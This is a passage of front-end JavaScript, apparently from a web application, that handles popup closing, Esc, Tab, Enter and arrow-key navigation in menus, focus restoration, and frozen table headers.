    if (p.matches('.fld-out, .closing, .is-closing, .fl-cell-pop-hover')) return false;
    if (!p.getClientRects().length) return false;
    const cs = getComputedStyle(p);
    return cs.display !== 'none' && cs.visibility !== 'hidden' && parseFloat(cs.opacity) > 0.05;
  });
}
function flCloseAllPopups() {
  const call = (name, ...a) => { try { if (typeof window[name] === 'function') window[name](...a); } catch (_) {} };
  call('_fmClosePicker');
  call('flMenuClose'); call('flDropdownClose', true); call('_closeAllCardKebabs'); call('_hideMenuBackdrop');
  call('closeSortPanel'); call('closeColPicker'); call('flComboClose'); call('_taMultiClose'); call('_flDdClose', true);
  call('_projStaffMenuClose'); call('_closeInfoPopover'); call('flQcClose'); call('_teMenuClose'); call('_eqClosePicker');
  call('_fmCloseCellPicker'); call('flCompareCloseMenus'); call('_closeBulkExportMenus'); call('flForYouClose');
  // Anything still showing that opens by a class (.open / .show) closes the same way.
  _flOpenPops().forEach(p => {
    if (p.classList.contains('open')) p.classList.remove('open');
    else if (p.classList.contains('show')) p.classList.remove('show');
    else if (p.id === 'col-picker') p.remove();
  });
  document.querySelectorAll('[aria-expanded="true"][aria-haspopup]').forEach(b => b.setAttribute('aria-expanded', 'false'));
}
// Many popups close only through their own outside-press listener on document (the workspace
// switcher, the dashboard's add and layout menus, People, the unit combo, Find Results' pickers,
// the amount converter). The press below is used up before it reaches them, so they are handed
// a press of their own on the page's body, where nothing is: each sees "outside" and closes.
// Dec 2026, Jun: "some dropdown menus can't be exited out of if nothing is selected".
function _flPokeOutside(e) {
  const b = document.body; if (!b) return;
  const at = { bubbles: true, cancelable: true, composed: true, view: window, button: 0, buttons: 0,
    clientX: e ? e.clientX : 0, clientY: e ? e.clientY : 0 };
  // Marked, so rules that read a press on empty space as a choice (the list's "click away clears
  // the selection") can tell this stand-in from a person's press and leave the selection alone.
  const fire = (type, Ctor) => { try { const ev = new Ctor(type, at); ev._flPoke = true; b.dispatchEvent(ev); } catch (_) {} };
  const P = typeof PointerEvent === 'function' ? PointerEvent : MouseEvent;
  fire('pointerdown', P); fire('mousedown', MouseEvent); fire('pointerup', P); fire('mouseup', MouseEvent); fire('click', MouseEvent);
}
let _flPopEatUntil = 0;
if (typeof window !== 'undefined' && typeof document !== 'undefined') {
  window.addEventListener('pointerdown', e => {
    if (!e.isTrusted) return;   // _flPokeOutside's own press, or a script's: not a person's
    _flPopEatUntil = 0;   // a new press is its own: only the press that closed a popup is used up
    if (e.button > 2) return;
    const open = _flOpenPops(); if (!open.length) return;
    const t = e.target;
    if (t && t.closest && open.some(p => p.contains(t))) return;
    if (t && t.closest && t.closest('input:not([type=checkbox]):not([type=radio]):not([type=button]), textarea, select, [contenteditable="true"]')) return;
    flCloseAllPopups();
    if (_flOpenPops().length) _flPokeOutside(e);
    // Still open (a popup with a rule of its own we can't reach): the press goes through as it
    // used to, so its own rule closes it. A press must never leave a menu stuck open.
    if (_flOpenPops().length) return;
    _flPopEatUntil = Date.now() + 700;
    e.preventDefault(); e.stopPropagation(); e.stopImmediatePropagation();
  }, true);
  ['mousedown', 'mouseup', 'click', 'dblclick', 'auxclick', 'contextmenu'].forEach(type => window.addEventListener(type, e => {
    if (!e.isTrusted || !_flPopEatUntil || Date.now() > _flPopEatUntil) return;
    e.preventDefault(); e.stopPropagation(); e.stopImmediatePropagation();
    if (type === 'click' || type === 'contextmenu' || type === 'auxclick') _flPopEatUntil = 0;
  }, true));
}
// ── Esc closes the popup, never the form under it (Dec 2026) ─────────────────────
// Jun: "some Esc doesn't work and sometimes it escapes out of the whole form (try Edit Formula composition)".
// The dialog's Esc (hotkeys.js) ran before a picker's own Esc listener, so Esc in the composition's ingredient picker
// closed Edit Formula; some popups had no Esc at all. Now, while any popup or picker is open, Esc closes it and does
// nothing else; the next Esc reaches the dialog. Pickers that open from a field (not on the press list) are named here.
const FL_POP_ESC = FL_POP_OPEN + ', #fm-row-picker, #fm-cell-picker, #eq-multi-picker, #fl-combo-panel, .fl-cell-pop:not(.fl-cell-pop-hover)';
function _flEscPops() {
  if (typeof document === 'undefined') return [];
  return [...document.querySelectorAll(FL_POP_ESC)].filter(p => {
    if (p.matches('.fld-out, .closing, .is-closing, .fl-cell-pop-hover')) return false;
    if (!p.getClientRects().length) return false;
    const cs = getComputedStyle(p);
    return cs.display !== 'none' && cs.visibility !== 'hidden' && parseFloat(cs.opacity) > 0.05;
  });
}
if (typeof window !== 'undefined' && typeof document !== 'undefined') {
  window.addEventListener('keydown', e => {
    if (e.key !== 'Escape' || e.defaultPrevented || !e.isTrusted) return;
    if (document.querySelector('#prompt-modal-backdrop, #confirm-action-backdrop')) return;   // a question on top answers Esc first
    const open = _flEscPops(); if (!open.length) return;
    const ae = document.activeElement;
    const wasIn = !!ae && open.some(p => p.contains(ae));   // arrows had moved the focus onto a menu item (32w)
    flCloseAllPopups();
    if (_flEscPops().length) _flPokeOutside(null);
    _flPopRefocus(wasIn);
    e.preventDefault(); e.stopPropagation(); e.stopImmediatePropagation();
  }, true);
}
// ── Enter and Tab in a popup (Dec 2026) ───────────────────────────────────────
// Jun: "check Tab and Enter in the pickers too". A picker that closed (Enter picked, Esc) left the focus on the page,
// so the next Tab started from the top of it; Tab inside a menu walked its options and left it open. The control that
// opened a popup is remembered; when the popup closes with the focus lost, it goes back there. Tab closes the popup
// like a native select: the focus goes back to that control and the Tab moves on from it to the next field.
let _flPopOpener = null;
function _flPopFocusable(el) {
  return !!(el && el.isConnected && el.getClientRects().length && typeof el.focus === 'function' && !el.disabled);
}
let _flPopOpenerKey = null;
// A pick often redraws the toolbar the opener sat in (Test Analytics' Last): find the same control in the new markup.
function _flPopOpenerNow() {
  const o = _flPopOpener;
  if (_flPopFocusable(o)) return o;
  const k = _flPopOpenerKey; if (!k) return null;
  let el = k.id ? document.getElementById(k.id) : null;
  if (!el && k.onclick) {
    const same = [...document.querySelectorAll('[onclick]')].filter(x => x.getAttribute('onclick') === k.onclick && _flPopFocusable(x));
    el = same.find(x => x.textContent.trim() === k.text) || (same.length === 1 ? same[0] : null);
  }
  if (!el && k.path) {
    const anc = document.getElementById(k.path.anc);
    if (anc) { try { el = anc.querySelectorAll(k.path.sel)[k.path.i] || null; } catch (_) {} }
  }
  return _flPopFocusable(el) ? el : null;
}
function _flPopRefocus(force) {
  const a = document.activeElement;
  const lost = force || !a || a === document.body || !a.isConnected || !a.getClientRects().length;
  const o = lost ? _flPopOpenerNow() : null;
  if (o) { try { o.focus({ preventScroll: true }); } catch (_) {} }
}
if (typeof window !== 'undefined' && typeof document !== 'undefined') {
  const OPENER = 'button, a[href], a[onclick], input, select, textarea, [role="button"], [role="combobox"], [tabindex]';
  const note = t => {
    if (!t || !t.closest || _flEscPops().some(p => p.contains(t))) return;   // a press inside a popup is not its opener
    _flPopOpener = t.closest(OPENER) || null;
    const o = _flPopOpener;
    let path = null;
    if (o) {   // where it sits: the nearest ancestor with an id, and its place among the same kind of control in it
      const anc = o.parentElement && o.parentElement.closest('[id]');
      const sel = o.tagName.toLowerCase() + (o.classList[0] ? '.' + CSS.escape(o.classList[0]) : '');
      if (anc) path = { anc: anc.id, sel, i: [...anc.querySelectorAll(sel)].indexOf(o) };
    }
    _flPopOpenerKey = o ? { id: o.id || '', onclick: o.getAttribute('onclick') || '', text: o.textContent.trim(), path } : null;
  };
  window.addEventListener('pointerdown', e => { if (e.isTrusted) note(e.target); }, true);
  window.addEventListener('keydown', e => {
    if (!e.isTrusted) return;
    if (e.key === 'Enter' || e.key === ' ' || e.key === 'ArrowDown') { if (!_flEscPops().length) note(e.target); }
    // A redrawn toolbar rebuilds its dropdown buttons a moment later: look again until one is there.
    if (e.key === 'Enter' && _flEscPops().length) [60, 250, 600].forEach(ms => setTimeout(() => { if (!_flEscPops().length) _flPopRefocus(); }, ms));
    if (e.key !== 'Tab' || e.defaultPrevented) return;
    const open = _flEscPops(); if (!open.length) return;
    const a = document.activeElement;
    const inPop = a && open.some(p => p.contains(a));
    if (a && a !== document.body && !inPop) {
      if (a.matches('input, textarea, [contenteditable="true"]')) return;   // a combo's own field: its own Tab
      if (open.some(p => a.parentElement && a.parentElement.contains(p))) return;   // a panel right after its button: Tab goes into it
      flCloseAllPopups();   // the menu's button: the menu closes and the Tab moves on from the button
      if (_flEscPops().length) _flPokeOutside(null);
      return;
    }
    flCloseAllPopups();
    if (_flEscPops().length) _flPokeOutside(null);
    const o = _flPopOpenerNow();
    if (o) { try { o.focus({ preventScroll: true }); } catch (_) {} }
    // No preventDefault: the Tab now moves on from the control that opened the popup.
  }, true);
}
// Arrow keys in a plain menu (Views, Export, ⋯, sort, columns, workspace switcher):
// Down / Up walk its items and stop at the ends, Home / End jump. From the menu's
// own button (or nowhere) Down enters at the first item, Up at the last. Menus with
// their own key engine (fl-dd, fld, combo, ppick, unit combo) are left to it, and so
// is a text field, where arrows move the caret (32w).
const FL_POP_OWN_KEYS = '.fl-dd-menu, .fld-menu, .fl-combo-panel, .fl-ppick-menu, .fl-unit-combo-pop';
const FL_POP_ITEM = 'button:not([disabled]), a[href], a[onclick], [role^="menuitem"], [role="option"], input[type="checkbox"]:not([disabled]), input[type="radio"]:not([disabled]), [tabindex]:not([tabindex="-1"])';
function _flPopItems(p) {
  return [...p.querySelectorAll(FL_POP_ITEM)].filter(el => {
    if (!el.getClientRects().length) return false;
    const cs = getComputedStyle(el);
    return cs.visibility !== 'hidden' && cs.display !== 'none';
  });
}
function _flPopArrow(e) {
  if (e.defaultPrevented || e.altKey || e.ctrlKey || e.metaKey) return;
  const k = e.key;
  if (k !== 'ArrowDown' && k !== 'ArrowUp' && k !== 'Home' && k !== 'End') return;
  const open = _flOpenPops().filter(p => !p.matches(FL_POP_OWN_KEYS));
  if (!open.length) return;
  const a = document.activeElement;
  if (a && a.matches && a.matches('input:not([type="checkbox"]):not([type="radio"]), textarea, select, [contenteditable="true"]')) return;
  let pop = a && open.find(p => p.contains(a));
  const inside = !!pop;
  if (!pop) {
    if (k === 'Home' || k === 'End') return;
    const o = _flPopOpenerNow();
    if (a && a !== document.body && a !== o) return;   // focus is somewhere else on the page
    pop = open[open.length - 1];
  }
  const items = _flPopItems(pop);
  if (!items.length) return;
  let i = inside ? items.findIndex(el => el === a || el.contains(a)) : -1;
  if (k === 'Home') i = 0;
  else if (k === 'End') i = items.length - 1;
  else if (i < 0) i = k === 'ArrowDown' ? 0 : items.length - 1;
  else i = k === 'ArrowDown' ? Math.min(i + 1, items.length - 1) : Math.max(i - 1, 0);
  e.preventDefault();
  try { items[i].focus({ preventScroll: false }); items[i].scrollIntoView({ block: 'nearest' }); } catch (_) {}
}
if (typeof window !== 'undefined') window.addEventListener('keydown', _flPopArrow);   // bubble, last: own engines go first
const FL_POP_ROW = 'button, a, [role="menuitem"], [role="option"], li, label, .fl-menu-item, .pro-pop-row, .pro-ws-drop-item, [onclick]';
if (typeof document !== 'undefined') document.addEventListener('pointerover', e => {
  const t = e.target; if (!t || !t.closest) return;
  const pop = t.closest(FL_POP_SEL); if (!pop) return;
  const row = t.closest(FL_POP_ROW);
  if (!row || row === pop || !pop.contains(row) || row._flPopR) return;
  const pr = pop.getBoundingClientRect(), rr = row.getBoundingClientRect();
  if (rr.width < pr.width * 0.5) return;                     // a small control inside a row, not a row
  const inset = Math.max(0, Math.min(rr.left - pr.left, pr.right - rr.right));
  row.style.borderRadius = Math.max(4, Math.round(14 - inset)) + 'px';
  row._flPopR = true;
}, true);

// A list with nothing to show (dogfood 11 Dec: a new workspace read "No formulas match the current filters." with no
// filter set). Nothing on file yet says so; otherwise the filters hid them.
function flNoMatchMsg(noun, store) {
  const list = (typeof db !== 'undefined' && db && db[store]) || [];
  return list.some(x => x && !x.deletedAt) ? flMsg('ui.util.no_match_filters', { noun }, `No ${noun} match the current filters.`) : flMsg('ui.util.no_match_yet', { noun }, `No ${noun} yet.`);
}

// Frozen tables (.fl-freeze, 12-16): the header sticks to the top of its own box, and when the page scrolls the box's
// top out of sight it follows down to the top of the view (under a sticky control band), until the last rows.
(function () {
  if (typeof document === 'undefined') return;
  let raf = 0;
  const sync = () => {
    raf = 0;
    document.querySelectorAll('.fl-freeze').forEach(box => {
      const head = box.querySelector(':scope > table > thead');
      if (!head || !box.offsetParent) return;
      const port = box.closest('#content');
      let edge = port ? port.getBoundingClientRect().top : 0;
      const root = port || document;
      root.querySelectorAll('.tc-sticky-head, .fl-ctlbar').forEach(el => {
        if (!el.offsetParent || el.contains(box)) return;
        const b = el.getBoundingClientRect();
        if (b.top <= edge + 30 && b.bottom > edge && b.bottom < edge + 400) edge = b.bottom;   // a band stuck at the top
      });
      // Frozen columns wider than 60% of the box would leave the rest no room to scroll into view: let them scroll.
      const row = box.querySelector(':scope > table > tbody > tr');
      if (row) {
        const col = box.classList.contains('fl-freeze-col');
        const fw = [...row.children].filter((td, i) => (col && i === 0) || td.style.left !== '').reduce((a, td) => a + td.offsetWidth, 0);
        const narrow = fw > box.clientWidth * 0.6;
        box.classList.toggle('fl-freeze-narrow', narrow);
        // A cell scrolled into view (keyboard focus, find in page) lands beside the frozen column, under the header.
        const pl = narrow ? '' : `${fw}px`, pt = `${head.offsetHeight}px`;
        if (box.style.scrollPaddingLeft !== pl) box.style.scrollPaddingLeft = pl;
        if (box.style.scrollPaddingTop !== pt) box.style.scrollPaddingTop = pt;
      }
      // Room for a floating (macOS) scrollbar, so it never sits on the last row or column.
      const tb = box.querySelector(':scope > table');
      if (tb) {
        box.classList.toggle('fl-freeze-x', tb.offsetWidth > box.clientWidth + 1 - (box.classList.contains('fl-freeze-y') ? 14 : 0));
        box.classList.toggle('fl-freeze-y', tb.offsetHeight > box.clientHeight + 1 - (box.classList.contains('fl-freeze-x') ? 14 : 0));
      }
      const r = box.getBoundingClientRect();
      const dy = Math.max(0, Math.min(edge - r.top, r.height - head.offsetHeight * 2));
      const v = dy > 0 ? `translateY(${Math.round(dy)}px)` : '';
      head.querySelectorAll('th').forEach(th => { if (th.style.transform !== v) th.style.transform = v; });
    });
  };
  const ask = () => { if (!raf) raf = requestAnimationFrame(sync); };
  document.addEventListener('scroll', ask, true);
  window.addEventListener('resize', ask);
  // A table drawn while the page is scrolled down takes its place without waiting for the next scroll.
  if (typeof MutationObserver === 'function') new MutationObserver(ask).observe(document.documentElement, { childList: true, subtree: true });
  window.flFreezeSync = ask;
})();
